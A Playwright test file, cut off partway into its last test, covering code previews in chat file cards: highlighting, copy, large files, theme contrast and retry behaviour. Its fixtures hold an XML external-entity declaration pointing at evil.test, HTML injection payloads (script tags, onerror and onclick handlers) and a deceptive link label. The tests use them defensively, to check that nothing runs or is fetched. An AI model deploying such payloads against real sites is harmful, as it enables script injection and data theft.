/* Source-code previews in chat file cards. The Files viewer and file pane cases are in
 * app.spec.ts beside the other Files preview tests. */
import {test, expect} from '@playwright/test';
import {readFileSync} from 'node:fs';
import {languageOf} from '../src/code-languages';
import {turn, chatFiles, PAGE, REVENUE, pagePackage} from './harness/code-preview-shell';

const SHOTS = '../.artifacts/code-preview';

const SAMPLES: Record<string, {text: string; tokens: Record<string, string>}> = {
  'app.py': {text: '# Greeting\ndef greet(name: str) -> str:\n    return f"Hello, {name}"  # done\n', tokens: {keyword: 'def', comment: '# Greeting', title: 'greet'}},
  'main.js': {text: 'const total = 42;\nfunction add(a, b) { return a + b; } // sum\n', tokens: {keyword: 'const', number: '42', comment: '// sum'}},
  'view.tsx': {text: 'interface Point { x: number }\nexport const origin: Point = {x: 0};\n', tokens: {keyword: 'interface', title: 'Point'}},
  'Main.java': {text: 'public class Main {\n  public static void main(String[] args) { System.out.println("hi"); }\n}\n', tokens: {keyword: 'public', string: '"hi"'}},
  'util.c': {text: '#include <stdio.h>\nint main(void) { return 0; }\n', tokens: {keyword: 'int', meta: '#'}},
  'vec.cpp': {text: 'template <typename T>\nclass Vec { public: T* data = nullptr; };\n', tokens: {keyword: 'template', title: 'Vec'}},
  'Program.cs': {text: 'namespace App;\npublic record Item(string Name);\n', tokens: {keyword: 'namespace', title: 'Item'}},
  'server.go': {text: 'package main\nfunc main() { fmt.Println("go") }\n', tokens: {keyword: 'package', string: '"go"'}},
  'lib.rs': {text: 'fn main() {\n    let value: u32 = 7; // seven\n}\n', tokens: {keyword: 'fn', number: '7', comment: '// seven'}},
  'task.rb': {text: 'class Task\n  def run = puts("ok")\nend\n', tokens: {keyword: 'class', string: '"ok"'}},
  'index.php': {text: '<?php\nfunction hello($name) { echo "Hi $name"; }\n', tokens: {keyword: 'function', attr: '$name', meta: '<?php'}},
  'App.swift': {text: 'import SwiftUI\nlet count: Int = 3\n', tokens: {keyword: 'import', number: '3'}},
  'Main.kt': {text: 'fun main() {\n    val greeting = "hi"\n}\n', tokens: {keyword: 'fun', string: '"hi"'}},
  'report.sql': {text: 'SELECT name, COUNT(*) FROM users WHERE active = 1 -- live\n', tokens: {keyword: 'SELECT', comment: '-- live', number: '1'}},
  'deploy.sh': {text: '#!/bin/bash\nset -e\necho "Deploying $TARGET"\n', tokens: {meta: '#!/bin/bash', string: '"Deploying '}},
  'site.css': {text: '.card > h1 { color: #333; margin: 0 }\n/* note */\n', tokens: {tag: '.card > h1', attr: 'color', comment: '/* note */'}},
  'config.yaml': {text: 'name: service\nreplicas: 3\nenabled: true\n', tokens: {attr: 'name', number: '3'}},
};
const XML = `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE catalog [<!ENTITY remote SYSTEM "https://evil.test/entity">]>
<!-- A catalog with a namespace -->
<cat:catalog xmlns:cat="urn:example:catalog" version="2">
  <cat:book id="b1" lang='en'>
    <title>Tea &amp; Code &remote;</title>
    <price currency="EUR">12.50</price>
  </cat:book>
  <![CDATA[ <not-an-element> ]]>
</cat:catalog>
`;

test.describe('language detection', () => {
  test('a name gives its language, and an unknown or ambiguous name is plain text', () => {
    expect(['a.py', 'B.JS', 'c.tsx', 'x.h', 'y.hpp', 'Program.cs', 'Gemfile', '.bashrc', 'pom.xml', 'feed.rss', 'notes.yml', 'dir/run.sh']
      .map(name => languageOf(name)?.label)).toEqual(['Python', 'JavaScript', 'TypeScript', 'C', 'C++', 'C#', 'Ruby', 'Shell', 'XML', 'XML', 'YAML', 'Shell']);
    for (const name of ['notes.txt', 'README', 'Makefile', 'data.m', 'archive.tar.gz', '.gitignore', 'x.', '', 'toString', '__proto__', 'a.constructor'])
      expect(languageOf(name), name).toBeNull();
  });
});

test('the major languages show highlighted source with line numbers', async ({page}) => {
  const {card, outside, chunks} = await chatFiles(page, Object.entries(SAMPLES).map(([name, {text}]) => ({name, text})));
  for (const [name, {text, tokens}] of Object.entries(SAMPLES)) {
    const code = card(name).locator('pre.code-body');
    await expect(code, name).toHaveAttribute('data-highlight', 'done');
    await expect(card(name).locator('.code-lang')).toContainText(languageOf(name)!.label);
    const lines = text.replace(/\n$/, '').split('\n');
    await expect(code.locator('.code-line')).toHaveCount(lines.length);
    // The whitespace and the text are the file's own.
    await expect(code.locator('.code-text')).toHaveText(lines, {useInnerText: true});
    expect(await code.locator('.code-line').evaluateAll(rows => rows.map(row => row.getAttribute('data-line')))).toEqual(lines.map((_, i) => String(i + 1)));
    for (const [role, piece] of Object.entries(tokens))
      expect(await code.locator(`.tok-${role}`).allTextContents(), `${name} ${role}`).toContainEqual(expect.stringContaining(piece));
  }
  expect(chunks.filter(path => /^code\/worker-[\w-]+\.js$/.test(path)).length).toBeGreaterThan(0);
  // One shared worker highlighted the files in turn: never two at once, and at most one restart.
  expect(await page.evaluate(() => (window as any).codeWorkersAtOnce)).toBe(1);
  expect(await page.evaluate(() => (window as any).codeWorkers)).toBeLessThanOrEqual(2);
  expect(outside).toEqual([]);
});

test('XML shows its declaration, comments, namespaces, attributes and nested elements, and resolves no entity', async ({page}) => {
  // The host types XML as plain text; a file whose bytes look like HTML comes as HTML, and its XML name shows the source first.
  const {card, outside} = await chatFiles(page, [{name: 'catalog.xml', text: XML}, {name: 'feed.xml', type: 'text/html',
    text: '<rss><channel><script>window.injected = true</script><title>News</title></channel></rss>\n'}]);
  const code = card('catalog.xml').locator('pre.code-body');
  await expect(code).toHaveAttribute('data-highlight', 'done');
  await expect(card('catalog.xml').locator('.code-lang')).toContainText('XML · 10 lines');
  expect(await code.locator('.tok-meta').allTextContents()).toEqual(expect.arrayContaining([expect.stringContaining('<?xml'), 'cat:', 'xmlns:',
    expect.stringContaining('DOCTYPE catalog'), expect.stringContaining('<!ENTITY remote'), '&amp;', '&remote;', expect.stringContaining('<![CDATA[')]));
  expect(await code.locator('.tok-comment').allTextContents()).toEqual(['<!-- A catalog with a namespace -->']);
  expect(await code.locator('.tok-tag').allTextContents()).toEqual(expect.arrayContaining(['catalog', 'book', 'title', 'price']));
  expect(await code.locator('.tok-attr').allTextContents()).toEqual(expect.arrayContaining(['cat', 'version', 'id', 'lang', 'currency']));
  expect(await code.locator('.tok-string').allTextContents()).toEqual(expect.arrayContaining([expect.stringContaining('urn:example:catalog'), expect.stringContaining('EUR')]));
  // The entity stays a reference in the text; nothing was fetched.
  await expect(code).toContainText('Tea &amp; Code &remote;');
  const feed = card('feed.xml');
  await expect(feed.getByRole('button', {name: 'Source'})).toHaveAttribute('aria-pressed', 'true');
  await expect(feed.locator('iframe')).toHaveCount(0);
  await expect(feed.locator('pre.code-body')).toContainText('<script>window.injected = true</script>');
  await feed.getByRole('button', {name: 'Page'}).click();
  await expect(feed.locator('iframe.file-preview-frame')).toHaveAttribute('sandbox', '');
  await page.waitForTimeout(200);
  expect(await page.evaluate(() => (window as any).injected)).toBeUndefined();
  expect(outside).toEqual([]);
});

test('markup in a source file is text: no element or script from the file reaches the page', async ({page}) => {
  const hostile = '<script>window.injected = true</script>\n<img src="https://evil.test/x.png" onerror="window.injected = true">\n'
    + '"</span><b onclick="window.injected=true">bold</b>\n`${alert(1)}`\n';
  const {card, outside} = await chatFiles(page, [{name: 'hostile.js', text: hostile}, {name: 'hostile.txt', text: hostile},
    {name: 'page.html', type: 'text/html', text: '<!doctype html><html><body><h1>Title</h1><script>window.injected = true</script></body></html>\n'},
    {name: 'notes.md', type: 'text/markdown', text: '# Notes\n\n- Owner: Alice\n- Stage: -\n\n<script>window.injected = true</script>\n\n```python\ndef total(rows):\n    return sum(rows)  # <b>no</b>\n```\n\nSee [example.com](https://example.com.evil.test/a).\n'}]);
  for (const name of ['hostile.js', 'hostile.txt']) {
    const code = card(name).locator('pre.code-body');
    await expect(code).toHaveAttribute('data-highlight', name.endsWith('.js') ? 'done' : 'plain');
    await expect(code.locator('.code-text').first()).toHaveText('<script>window.injected = true</script>');
    await expect(code).toContainText('"</span><b onclick="window.injected=true">bold</b>');
    await expect(code.locator('script, img, b, [onclick], [onerror], [style]')).toHaveCount(0);
    // Only the code view's own fixed classes.
    const classes = await code.locator('[class]').evaluateAll(nodes => [...new Set(nodes.flatMap(node => [...node.classList]))]);
    expect(classes.every(name => /^(code-line|code-text|tok-(comment|keyword|string|number|title|tag|attr|meta))$/.test(name)), classes.join(' ')).toBe(true);
  }
  // HTML and Markdown keep their page and document views, and also show their source as text.
  const html = card('page.html');
  await expect(html.locator('iframe.file-preview-frame')).toBeVisible();
  await html.getByRole('button', {name: 'Source'}).click();
  await expect(html.locator('pre.code-body')).toHaveAttribute('data-highlight', 'done');
  await expect(html.locator('.code-lang')).toContainText('HTML');
  await expect(html.locator('pre.code-body .tok-tag').first()).toHaveText('html');
  await expect(html.locator('pre.code-body script')).toHaveCount(0);
  const md = card('notes.md');
  await expect(md.locator('.md-doc h1')).toHaveText('Notes');
  // A label that reads as another host's address shows the host that the link opens.
  await expect(md.locator('.md-doc a')).toHaveText('example.com (example.com.evil.test)');
  // `Key: value` lines under the first heading are a property card; a dash shows muted.
  await expect(md.locator('.md-props dt')).toHaveText(['Owner', 'Stage']);
  await expect(md.locator('.md-props dd.md-empty')).toHaveText('-');
  // A fenced block is highlighted by the same worker, as text only, and has its own Copy button.
  const block = md.locator('.md-code code');
  await expect(block).toHaveAttribute('data-highlight', 'done');
  await expect(block.locator('.tok-keyword').first()).toHaveText('def');
  await expect(block).toHaveText('def total(rows):\n    return sum(rows)  # <b>no</b>');
  await expect(block.locator('b')).toHaveCount(0);
  await expect(md.getByRole('button', {name: 'Copy the Python code'})).toBeVisible();
  await md.getByRole('button', {name: 'Source'}).click();
  await expect(md.locator('.code-lang')).toContainText('Markdown');
  await expect(md.locator('pre.code-body')).toContainText('<script>window.injected = true</script>');
  await page.waitForTimeout(200);
  expect(await page.evaluate(() => (window as any).injected)).toBeUndefined();
  expect(outside).toEqual([]);
});

test('copy gives the file text without line numbers, and download keeps the original bytes', async ({page, context}) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write'], {origin: 'https://chat.test'});
  const text = 'def main():\r\n\tprint("tabs\tand ünïcödé ✓ 🚀")\r\n\r\n    return 0\r\n';
  const json = '{"b":[1,2],"a":{"c":"x"}}';
  const {card} = await chatFiles(page, [{name: 'tool.py', text}, {name: 'data.json', type: 'application/json', text: json}]);
  const code = card('tool.py').locator('pre.code-body');
  await expect(code).toHaveAttribute('data-highlight', 'done');
  await expect(code.locator('.code-line')).toHaveCount(4);
  // A tab stays a tab, drawn four columns wide.
  expect(await code.locator('.code-text').nth(1).textContent()).toBe('\tprint("tabs\tand ünïcödé ✓ 🚀")');
  expect(await code.evaluate(node => getComputedStyle(node).tabSize)).toBe('4');
  await card('tool.py').getByRole('button', {name: 'Copy the text of tool.py'}).click();
  await expect(card('tool.py').locator('.code-copied')).toHaveText('Copied');
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(text);
  // A selection of the code holds no line numbers.
  const selected = await code.evaluate(node => { getSelection()!.selectAllChildren(node); return getSelection()!.toString(); });
  expect(selected.startsWith('def main():')).toBe(true);
  expect(selected).not.toMatch(/^\d/m);
  // JSON shows formatted, and Copy gives the file's own text. Source shows it as written.
  const data = card('data.json');
  await expect(data.locator('.code-lang')).toContainText('JSON · formatted');
  await expect(data.locator('.code-line')).toHaveCount(9);
  await data.getByRole('button', {name: 'Copy the text of data.json'}).click();
  await expect(data.locator('.code-copied')).toHaveText('Copied');
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(json);
  await data.getByRole('button', {name: 'Source'}).click();
  await expect(data.locator('.code-lang')).toHaveText('JSON · 1 line');
  await expect(data.locator('.code-text')).toHaveText(json);
  await data.getByRole('button', {name: 'Formatted'}).click();
  await expect(data.locator('.code-line')).toHaveCount(9);
  // Without a clipboard (an insecure page or some embedded clients), Copy says that it failed.
  await page.evaluate(() => Object.defineProperty(navigator, 'clipboard', {value: undefined, configurable: true}));
  await card('tool.py').getByRole('button', {name: 'Copy the text of tool.py'}).click();
  await expect(card('tool.py').locator('.code-copied')).toHaveText('Copy failed');
  await card('tool.py').getByRole('button', {name: 'More actions'}).click();
  const [download] = await Promise.all([page.waitForEvent('download'), page.getByRole('menu', {name: 'More actions for tool.py'}).getByRole('menuitem', {name: 'Download', exact: true}).click()]);
  expect(readFileSync(await download.path()).toString('utf8')).toBe(text);
});

test('empty, unknown and invalid files show readable plain text', async ({page}) => {
  // Deeply nested JSON would grow by the square of its depth when formatted: it shows as written.
  const deep = '['.repeat(3000) + ']'.repeat(3000);
  const {card} = await chatFiles(page, [{name: 'empty.py', text: ''}, {name: 'notes.unknownext', text: 'just words\n  indented\n'},
    {name: 'deep.json', type: 'application/json', text: deep},
    {name: 'broken.json', type: 'text/plain', text: '{"open": [1, 2,\n'}, {name: 'bad.py', data: Buffer.from([0x64, 0x65, 0x66, 0xff, 0xfe, 0x0a])}]);
  await expect(card('empty.py').getByText('This file is empty.')).toBeVisible();
  await expect(card('empty.py').locator('.code-lang')).toHaveText('Python · 0 lines');
  const plain = card('notes.unknownext');
  await expect(plain.locator('.code-lang')).toHaveText('Plain text · 2 lines');
  await expect(plain.locator('pre.code-body')).toHaveAttribute('data-highlight', 'plain');
  await expect(plain.locator('.code-text')).toHaveText(['just words', '  indented'], {useInnerText: true});
  await expect(card('broken.json').locator('pre.code-body')).toHaveAttribute('data-highlight', 'done');
  await expect(card('broken.json').locator('.code-text')).toHaveText('{"open": [1, 2,');
  await expect(card('deep.json').locator('.code-lang')).toHaveText('JSON · 1 line');
  await expect(card('deep.json').locator('.code-text')).toHaveText(deep);
  // Bytes that are not UTF-8 show the replacement character.
  await expect(card('bad.py').locator('.code-text')).toHaveText('def��');
});

test('large and minified files have bounded, readable previews and never widen the page', async ({page}) => {
  // Twenty thousand drawn lines take a few seconds on a loaded runner.
  test.setTimeout(60_000);
  const many = Array.from({length: 25_000}, (_, i) => `x${i}`).join('\n') + '\n';
  const minified = 'var a=' + Array.from({length: 9000}, (_, i) => `{"k${i}":[${i},"v"]}`).join(',') + ';';
  const tokens = ('1,'.repeat(10) + '\n').repeat(6_000);
  const big = 'print("row")\n'.repeat(19_000);
  const {card} = await chatFiles(page, [{name: 'many.py', text: many}, {name: 'bundle.min.js', text: minified},
    {name: 'numbers.js', text: tokens}, {name: 'big.py', text: big, size: 400 * 1024}]);
  // More lines than the page draws: the first 20,000 lines, and a note.
  const lines = card('many.py');
  await expect(lines.locator('.code-lang')).toHaveText('Python · 25,000 lines');
  await expect(lines.locator('.code-line')).toHaveCount(20_000);
  await expect(lines.getByText('Showing the first 20,000 of 25,000 lines. Download the file for the rest.')).toBeVisible();
  // A minified line shows without colours, and scrolls inside the code box.
  const code = card('bundle.min.js').locator('pre.code-body');
  await expect(code).toHaveAttribute('data-highlight', 'large');
  await expect(code.locator('.code-line')).toHaveCount(1);
  expect(await code.evaluate(node => node.scrollWidth > node.clientWidth * 10)).toBe(true);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
  // Wrapping keeps the line in the box.
  const wrap = card('bundle.min.js').getByRole('button', {name: 'Wrap lines'});
  await wrap.click();
  await expect(wrap).toHaveAttribute('aria-pressed', 'true');
  expect(await code.evaluate(node => node.scrollWidth <= node.clientWidth + 1)).toBe(true);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
  await wrap.click();
  // Too many tokens: plain text with a note, and the text is complete.
  const numbers = card('numbers.js');
  await expect(numbers.locator('pre.code-body')).toHaveAttribute('data-highlight', 'large');
  await expect(numbers.getByText('Shown without colours: the file is too large, or its lines too long, to highlight quickly.')).toBeVisible();
  await expect(numbers.locator('.code-line')).toHaveCount(6_000);
  expect((await numbers.locator('.code-text').allTextContents()).join('\n') + '\n').toBe(tokens);
  // A file over the preview text limit says so and keeps its download.
  await expect(card('big.py').getByText('Showing the first 256 KiB. Download the file for the rest.')).toBeVisible();
  await card('big.py').getByRole('button', {name: 'More actions'}).click();
  await expect(page.getByRole('menu', {name: 'More actions for big.py'}).getByRole('menuitem', {name: 'Download', exact: true})).toBeEnabled();
  await page.keyboard.press('Escape');
});

const THEMES = ['dark', 'light', 'graphite', 'daylight', 'paper', 'sage', 'dusk', 'contrast'] as const;
const PALETTE = `class TokenTest:  # comment
    @decorator
    def run(self, value=42, flag=True):
        return "text" + str(value)
`;

for (const theme of THEMES) {
  test(`code colours keep their contrast in the ${theme} theme`, async ({page}) => {
    const {card} = await chatFiles(page, [{name: 'palette.py', text: PALETTE}, {name: 'palette.xml', text: XML}], {theme});
    for (const name of ['palette.py', 'palette.xml']) await expect(card(name).locator('pre.code-body')).toHaveAttribute('data-highlight', 'done');
    const ratios = await page.evaluate(() => {
      const rgb = (value: string) => value.match(/[\d.]+/g)!.slice(0, 3).map(Number);
      const lum = (value: string) => {
        const [r, g, b] = rgb(value).map(c => { c /= 255; return c <= 0.03928 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4; });
        return 0.2126 * r + 0.7152 * g + 0.0722 * b;
      };
      const ratio = (a: string, b: string) => { const [x, y] = [lum(a), lum(b)].sort((p, q) => q - p); return (x + 0.05) / (y + 0.05); };
      // The colour that is drawn behind a node: its own or its nearest ancestor's opaque background.
      const behind = (node: Element | null): string => {
        for (; node; node = node.parentElement) {
          const colour = getComputedStyle(node).backgroundColor, alpha = colour.match(/[\d.]+/g)!;
          if (alpha.length < 4 || Number(alpha[3]) > 0) return colour;
        }
        return 'rgb(255, 255, 255)';
      };
      const out: Record<string, number> = {};
      for (const pre of document.querySelectorAll<HTMLElement>('pre.code-body')) {
        for (const node of pre.querySelectorAll<HTMLElement>('.code-text, [class^="tok-"]')) {
          const key = node.className || 'text';
          out[key] = Math.min(out[key] ?? 99, ratio(getComputedStyle(node).color, behind(node)));
        }
        // The line numbers are drawn in the gutter's own colour.
        const line = pre.querySelector('.code-line')!;
        out.number = Math.min(out.number ?? 99, ratio(getComputedStyle(line, '::before').color, getComputedStyle(line, '::before').backgroundColor));
      }
      return out;
    });
    expect(Object.keys(ratios).sort()).toEqual(['code-text', 'number', 'tok-attr', 'tok-comment', 'tok-keyword', 'tok-meta', 'tok-number',
      'tok-string', 'tok-tag', 'tok-title']);
    const least = theme === 'contrast' ? 7 : 4.5;
    for (const [role, value] of Object.entries(ratios)) expect(value, `${theme} ${role}`).toBeGreaterThanOrEqual(least);
    if (theme === 'graphite' || theme === 'daylight' || theme === 'contrast')
      await card('palette.xml').screenshot({path: `${SHOTS}/xml-${theme}.png`});
  });
}

test('a code preview fits a phone, with its controls large enough to touch and keyboard scrolling', async ({page}) => {
  const long = 'def main():\n    value = "' + 'a long line that would widen the page '.repeat(12) + '"\n    return value\n';
  const {card} = await chatFiles(page, [{name: 'phone.py', text: long}], {width: 390, theme: 'daylight'});
  const code = card('phone.py').locator('pre.code-body');
  await expect(code).toHaveAttribute('data-highlight', 'done');
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
  const box = await code.boundingBox();
  expect(box!.x + box!.width).toBeLessThanOrEqual(390);
  for (const name of ['Wrap lines', 'Copy the text of phone.py']) expect((await card('phone.py').getByRole('button', {name}).boundingBox())!.height).toBeGreaterThanOrEqual(44);
  // The code box takes keyboard focus and scrolls with the arrow keys.
  await code.focus();
  await expect(code).toBeFocused();
  await page.keyboard.press('ArrowRight');
  await page.keyboard.press('End');
  await expect.poll(() => code.evaluate(node => node.scrollLeft)).toBeGreaterThan(0);
  await card('phone.py').screenshot({path: `${SHOTS}/python-phone-scroll.png`});
  await card('phone.py').getByRole('button', {name: 'Wrap lines'}).click();
  expect(await code.evaluate(node => node.scrollWidth <= node.clientWidth + 1)).toBe(true);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
  await card('phone.py').screenshot({path: `${SHOTS}/python-phone-wrapped.png`});
});

test('previews of the same text share one highlighting job', async ({page}) => {
  const text = 'def twin():\n    return 1\n';
  const {card} = await chatFiles(page, [{name: 'one.py', text}, {name: 'two.py', text}, {name: 'three.py', text: 'x = 3\n'}]);
  for (const name of ['one.py', 'two.py', 'three.py']) await expect(card(name).locator('pre.code-body')).toHaveAttribute('data-highlight', 'done');
  expect(await page.evaluate(() => (window as any).codeJobs)).toBe(2);
});

test('a highlighter that does not load leaves readable text with a note', async ({page}) => {
  const {card, release} = await chatFiles(page, [{name: 'a.py', text: 'def a():\n    pass\n'}, {name: 'b.go', text: 'package b\n'},
    {name: 'table.csv', type: 'text/csv', text: 'name,count\nalpha,1\n'},
    {name: 'table.tsv', type: 'text/tab-separated-values', text: 'name\tcount\nbeta\t"2"\n'},
    {name: 'clip.webm', type: 'video/webm', text: 'not decoded here'}, {name: 'tone.mp3', type: 'audio/mpeg', text: 'not decoded here'}],
    {stallWorker: true});
  await expect(card('a.py').locator('pre.code-body')).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(10_100);
  for (const name of ['a.py', 'b.go']) {
    await expect(card(name).locator('pre.code-body')).toHaveAttribute('data-highlight', 'unavailable');
    await expect(card(name).getByText('Shown without colours: the highlighter could not start.')).toBeVisible();
  }
  await expect(card('a.py').locator('.code-text')).toHaveText(['def a():', '    pass'], {useInnerText: true});
  // Try again on one preview starts a new worker, and every preview that could not start tries again.
  release();
  await card('a.py').getByRole('button', {name: 'Try again to highlight a.py'}).click();
  for (const name of ['a.py', 'b.go']) await expect(card(name).locator('pre.code-body')).toHaveAttribute('data-highlight', 'done');
  await expect(card('a.py').locator('.tok-keyword').first()).toHaveText('def');
  expect(await page.evaluate(() => (window as any).codeWorkers)).toBe(2);
  // A CSV file shows a table, and its source on request.
  const table = card('table.csv');
  await expect(table.locator('.file-preview-table td')).toHaveText(['alpha', '1']);
  await table.getByRole('button', {name: 'Source'}).click();
  await expect(table.locator('.code-text')).toHaveText(['name,count', 'alpha,1']);
  await expect(table.locator('.code-lang')).toHaveText('Plain text · 2 lines');
  // A TSV file is a table split at tabs, with no quoting; video and audio get the
  // browser's own controls and start only when the member starts them.
  await expect(card('table.tsv').locator('.file-preview-table td')).toHaveText(['beta', '"2"']);
  for (const [name, tag] of [['clip.webm', 'video'], ['tone.mp3', 'audio']]) {
    const media = card(name).locator(tag);
    await expect(media).toHaveAttribute('controls', '');
    expect(await media.evaluate(element => (element as HTMLMediaElement).autoplay)).toBe(false);
  }
});

test('a highlighter that stops on a text says so, and the second stop is kept', async ({page}) => {
  const {card} = await chatFiles(page, [{name: 'a.py', text: 'def a():\n    pass\n'}], {fakeWorker: 'crash'});
  const preview = card('a.py'), code = preview.locator('pre.code-body');
  await expect(code).toHaveAttribute('data-highlight', 'crashed');
  await expect(preview.getByText('Shown without colours: the highlighter stopped.')).toBeVisible();
  await expect(preview.getByRole('button', {name: 'Try again to highlight a.py'})).toBeVisible();
  await expect(preview.locator('.code-text')).toHaveText(['def a():', '    pass'], {useInnerText: true});
  const reopen = async () => {
    await preview.getByRole('button', {name: 'More actions'}).click();
    await page.getByRole('menu', {name: 'More actions for a.py'}).getByRole('menuitem', {name: 'Hide'}).click();
    await preview.getByRole('button', {name: 'More actions'}).click();
    await page.getByRole('menu', {name: 'More actions for a.py'}).getByRole('menuitem', {name: 'Preview'}).click();
  };
  await reopen();
  await expect(code).toHaveAttribute('data-highlight', 'stopped');
  await expect(preview.getByText('Shown without colours: the highlighter stopped on this file.')).toBeVisible();
  await reopen();
  await expect(code).toHaveAttribute('data-highlight', 'stopped');
  expect(await page.evaluate(() => (window as any).codeJobs)).toBe(2);
});

test('a text past its time limit is tried once more, and then kept as too large', async ({page}) => {
  const {card} = await chatFiles(page, [{name: 'a.py', text: 'def a():\n    pass\n'}], {fakeWorker: 'silent'});
  const preview = card('a.py'), code = preview.locator('pre.code-body');
  await expect(code).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(3_100);
  await expect(code).toHaveAttribute('data-highlight', 'late');
  await expect(preview.getByText('Shown without colours: highlighting took too long.')).toBeVisible();
  const reopen = async () => {
    await preview.getByRole('button', {name: 'More actions'}).click();
    await page.getByRole('menu', {name: 'More actions for a.py'}).getByRole('menuitem', {name: 'Hide'}).click();
    await preview.getByRole('button', {name: 'More actions'}).click();
    await page.getByRole('menu', {name: 'More actions for a.py'}).getByRole('menuitem', {name: 'Preview'}).click();
  };
  await reopen();
  await page.clock.runFor(3_100);
  await expect(code).toHaveAttribute('data-highlight', 'large');
  await reopen();
  await expect(code).toHaveAttribute('data-highlight', 'large');
  expect(await page.evaluate(() => (window as any).codeJobs)).toBe(2);
});

test('a late text that later succeeds starts again from no strikes, and each kind counts on its own', async ({page}) => {
  const {card, more} = await chatFiles(page, [{name: 'a.py', text: 'def a():\n    pass\n'}], {fakeWorker: 'silent'});
  const preview = card('a.py'), code = preview.locator('pre.code-body');
  await expect(code).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(3_100);
  await expect(code).toHaveAttribute('data-highlight', 'late');
  // A worker failure is another kind: it does not make the text too large.
  await page.evaluate(() => { (window as any).fakeMode = 'crash'; });
  await preview.getByRole('button', {name: 'Try again to highlight a.py'}).click();
  await expect(code).toHaveAttribute('data-highlight', 'crashed');
  await page.evaluate(() => { (window as any).fakeMode = 'ok'; });
  await preview.getByRole('button', {name: 'Try again to highlight a.py'}).click();
  await expect(code).toHaveAttribute('data-highlight', 'done');
  // Eight other files push the answer out of the cache; the next late run is a first strike again.
  await more(Array.from({length: 8}, (_, i) => ({name: `f${i}.py`, text: `x = ${i}\n`})));
  for (let i = 0; i < 8; i++) await expect(card(`f${i}.py`).locator('pre.code-body')).toHaveAttribute('data-highlight', 'done');
  await page.evaluate(() => { (window as any).fakeMode = 'silent'; });
  await preview.getByRole('button', {name: 'More actions'}).click();
  await page.getByRole('menu', {name: 'More actions for a.py'}).getByRole('menuitem', {name: 'Hide'}).click();
  await preview.getByRole('button', {name: 'More actions'}).click();
  await page.getByRole('menu', {name: 'More actions for a.py'}).getByRole('menuitem', {name: 'Preview'}).click();
  await expect(code).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(3_100);
  await expect(code).toHaveAttribute('data-highlight', 'late');
});

test('two chat files with the same name keep their own view', async ({page}) => {
  const html = (n: number) => `<!doctype html><html><body><h1>Page ${n}</h1></body></html>\n`;
  const {card} = await chatFiles(page, [{name: 'index.html', type: 'text/html', text: html(1)}, {name: 'index.html', type: 'text/html', text: html(2)}]);
  const [first, second] = [card('index.html').nth(0), card('index.html').nth(1)];
  await first.getByRole('button', {name: 'Source'}).click();
  await expect(first.locator('pre.code-body')).toContainText('Page 1');
  await expect(second.getByRole('button', {name: 'Page'})).toHaveAttribute('aria-pressed', 'true');
  await expect(second.locator('iframe.file-preview-frame')).toBeVisible();
});

test('Try again is large enough to touch at phone width', async ({page}) => {
  const {card} = await chatFiles(page, [{name: 'a.py', text: 'def a():\n    pass\n'}], {width: 390, fakeWorker: 'crash'});
  const button = card('a.py').getByRole('button', {name: 'Try again to highlight a.py'});
  await expect(button).toBeVisible();
  expect((await button.boundingBox())!.height).toBeGreaterThanOrEqual(44);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
});

test('Try again reruns only the previews on a retry note, and others keep their colours', async ({page}) => {
  const {card, more} = await chatFiles(page, [{name: 'late.py', text: 'def late():\n    pass\n'}], {fakeWorker: 'silent'});
  const late = card('late.py').locator('pre.code-body');
  await expect(late).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(3_100);
  await expect(late).toHaveAttribute('data-highlight', 'late');
  // Nine more files are highlighted, so some of their answers are no longer kept.
  await page.evaluate(() => { (window as any).fakeMode = 'ok'; });
  await more(Array.from({length: 9}, (_, i) => ({name: `ok${i}.py`, text: `y = ${i}\n`})));
  for (let i = 0; i < 9; i++) await expect(card(`ok${i}.py`).locator('pre.code-body')).toHaveAttribute('data-highlight', 'done');
  const jobs = await page.evaluate(() => (window as any).codeJobs);
  await card('late.py').getByRole('button', {name: 'Try again to highlight late.py'}).click();
  await expect(late).toHaveAttribute('data-highlight', 'done');
  for (let i = 0; i < 9; i++) await expect(card(`ok${i}.py`).locator('pre.code-body')).toHaveAttribute('data-highlight', 'done');
  expect(await page.evaluate(() => (window as any).codeJobs)).toBe(jobs + 1);
});

test('Try again runs its own late file again, and not the other late files', async ({page}) => {
  const {card} = await chatFiles(page, [{name: 'a.py', text: 'a = 1\n'}, {name: 'b.py', text: 'b = 2\n'}], {fakeWorker: 'silent'});
  const [a, b] = [card('a.py').locator('pre.code-body'), card('b.py').locator('pre.code-body')];
  await expect(a).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(3_100);
  await expect(a).toHaveAttribute('data-highlight', 'late');
  await expect(b).toHaveAttribute('data-highlight', 'pending');
  await page.clock.runFor(3_100);
  await expect(b).toHaveAttribute('data-highlight', 'late');
  const jobs = await page.evaluate(() => (window as any).codeJobs);
  // a.py runs again and is late a second time: it is kept as too large. b.py did not run again.
  await card('a.py').getByRole('button', {name: 'Try again to highlight a.py'}).click();
  await expect(a).toHaveAttribute('data-highlight', 'pending');
  await expect(b).toHaveAttribute('data-highlight', 'late');
  await page.clock.runFor(3_100);
  await expect(a).toHaveAttribute('data-highlight', 'large');
  await page.clock.runFor(3_100);
  await expect(b).toHaveAttribute('data-highlight', 'late');
  expect(await page.evaluate(() => (window as any).codeJobs)).toBe(jobs + 1);
});

test('Try again on a stopped file runs only that file, and a run after a missing worker counts', async ({page}) => {
  const {card} = await chatFiles(page, [{name: 'a.py', text: 'a = 1\n'}, {name: 'b.py', text: 'b = 2\n'}, {name: 'c.py', text: 'c = 3\n'}], {fakeWorker: 'crash'});
  const code = (name: string) => card(name).locator('pre.code-body');
